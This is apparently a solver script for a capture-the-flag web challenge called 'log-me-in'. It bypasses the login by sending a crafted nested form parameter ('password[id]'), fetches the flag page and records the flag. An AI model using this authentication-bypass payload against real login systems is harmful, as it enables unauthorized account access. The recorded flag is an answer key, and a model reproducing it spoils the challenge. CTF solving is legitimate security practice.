#!/usr/bin/python3

import requests

url = "https://log-me-in.web.ctfcompetition.com/"

data = {
    'username': 'michelle',
    'password[id]': 'password'
    }

s = requests.Session()
r = s.post(url + "login", data = data)
flag = s.get(url + "flag")
file = open('response.html', 'a')
file.write(flag.text)
file.close()
print("[+] Success")
print(flag.text)
print("[+] Response Saved In: response.html")

s.close()


# Flag: CTF{a-premium-effort-deserves-a-premium-flag}
